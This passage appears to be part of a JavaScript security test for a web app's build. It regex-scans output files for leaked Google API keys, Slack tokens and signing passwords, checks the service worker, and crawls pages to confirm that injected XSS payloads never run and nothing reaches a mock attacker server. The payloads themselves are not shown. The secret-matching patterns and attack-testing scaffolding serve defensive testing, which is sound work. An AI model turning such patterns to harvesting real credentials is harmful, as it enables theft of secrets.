    [/\bAIza[0-9A-Za-z_-]{35}\b/, 'a Google API key'],
    [/\bxox[abposr]-[A-Za-z0-9-]{10,}/, 'a Slack token'],
    [/ANDROID_KEY(STORE)?_PASSWORD\s*[:=]\s*["'][^"']+["']/, 'a signing password'],
  ];
  let files = 0;
  for (const file of walk(OUT)) {
    files++;
    const rel = relative(OUT, file).split(sep).join('/');
    if (SECRET_NAME.test(rel)) fail(`build: out/${rel} should not be published (source map, settings or secret-looking file)`);
    if (!/\.(js|mjs|html|txt|json|css|webmanifest|svg)$/.test(rel)) continue;
    const text = readFileSync(file, 'utf8');
    for (const [re, what] of SECRET_TEXT) if (re.test(text)) fail(`build: out/${rel} contains what looks like ${what}`);
    if (/\/\/[#@]\s*sourceMappingURL=(?!data:)/.test(text)) fail(`build: out/${rel} links a source map`);
    if (rel.endsWith('.html')) {
      for (const [, tag, attr, url] of text.matchAll(/<(script|link|img|iframe|source|video|audio)\b[^>]*?\s(src|href)\s*=\s*["']?((?:https?:)?\/\/[^"'\s>]+)/gi)) {
        fail(`build: out/${rel} loads <${tag} ${attr}="${url}"> from another site`);
      }
    }
  }
  if (files === 0) fail('build: out/ is empty');

  // The generated service worker: stores only this site's own GET responses, imports no scripts and lists only
  // this site's own files.
  const sw = readFileSync(join(OUT, 'sw.js'), 'utf8');
  if (/importScripts\s*\(/.test(sw)) fail('sw.js: calls importScripts (a service worker may load no other scripts)');
  if (/\beval\s*\(|new\s+Function\s*\(/.test(sw)) fail('sw.js: turns text into code');
  if (!/request\.method !== 'GET' \|\| url\.origin !== self\.location\.origin\) return;/.test(sw)) {
    fail('sw.js: the fetch handler no longer leaves non-GET and other-origin requests alone before using the cache');
  }
  const listMatch = /const PRECACHE_URLS = (\[[\s\S]*?\]);/.exec(sw);
  if (!listMatch) fail('sw.js: no PRECACHE_URLS list');
  else {
    const urls = JSON.parse(listMatch[1]);
    for (const u of urls) {
      if (typeof u !== 'string' || !u.startsWith('/') || u.startsWith('//') || u.includes('://')) fail(`sw.js: precache list has ${JSON.stringify(u)}, not a path on this site`);
    }
    for (const forbidden of ['/_headers', '/_redirects', '/sw.js']) if (urls.includes(forbidden)) fail(`sw.js: precaches ${forbidden}`);
  }
  if (readFileSync(join(OUT, '_headers'), 'utf8') !== readFileSync('public/_headers', 'utf8')) fail('build: out/_headers differs from public/_headers');
  return files;
}

// ---------------------------------------------------------------------------------------------------------
const results = [];
try {
  const fileCount = buildChecks();
  results.push(`build: ${fileCount} files scanned`);
  results.push(`policy probes: ${await policyProbes()} outside requests blocked by the policy, none sent`);
  await framing();
  results.push('framing: done');
  for (const [label, bypass] of [['with policy', false], ['policy off', true]]) {
    const record = await crawl(label, bypass);
    for (const ran of record.ran) fail(`[${label}] a payload ran: ${ran}`);
    for (const d of record.dialogs) fail(`[${label}] a dialog opened: ${d}`);
    for (const ext of record.external) fail(`[${label}] a request to another site: ${ext}`);
    if (!bypass) for (const v of record.violations) fail(`[${label}] policy violation: ${v}`);
    // A policy message in the console with no matching violation event (other than Zod's probe) is still a failure.
    if (!bypass && record.violations.length === 0) {
      for (const text of record.cspConsole) if (!/unsafe-eval/.test(text) || record.evalProbes === 0) fail(`[${label}] policy message: ${text}`);
    }
    for (const e of record.pageErrors) (/__pwned|XSSMARK/.test(e) ? fail : (m) => warnings.push(m))(`[${label}] uncaught error: ${e}`);
    for (const e of record.consoleErrors) warnings.push(`[${label}] console error: ${e}`);
    results.push(`${label}: ${record.tabs ?? 0} report tabs opened, ${record.ran.length} payloads ran, ${record.external.length} outside requests, ${record.violations.length} violations (+${record.evalProbes} blocked Zod eval probe)`);
  }
} catch (error) {
  fail(`the test itself failed: ${error.stack ?? error}`);
} finally {
  await browser?.close().catch(() => {});
  appServer.close();
  attackerServer.close();
}

for (const line of results) console.log(`  ${line}`);
if (warnings.length) {
  const unique = [...new Set(warnings)];
  console.log(`\n${unique.length} warning(s), not failures:\n  ${unique.slice(0, 30).join('\n  ')}${unique.length > 30 ? '\n  ...' : ''}`);
}
if (failures.length) {
  console.error(`\nBrowser security test failed (${failures.length}):\n  ${[...new Set(failures)].join('\n  ')}`);
  process.exit(1);
}
console.log('\nBrowser security test passed: no payload ran, nothing was sent to another site, framing is refused and the policy holds.');
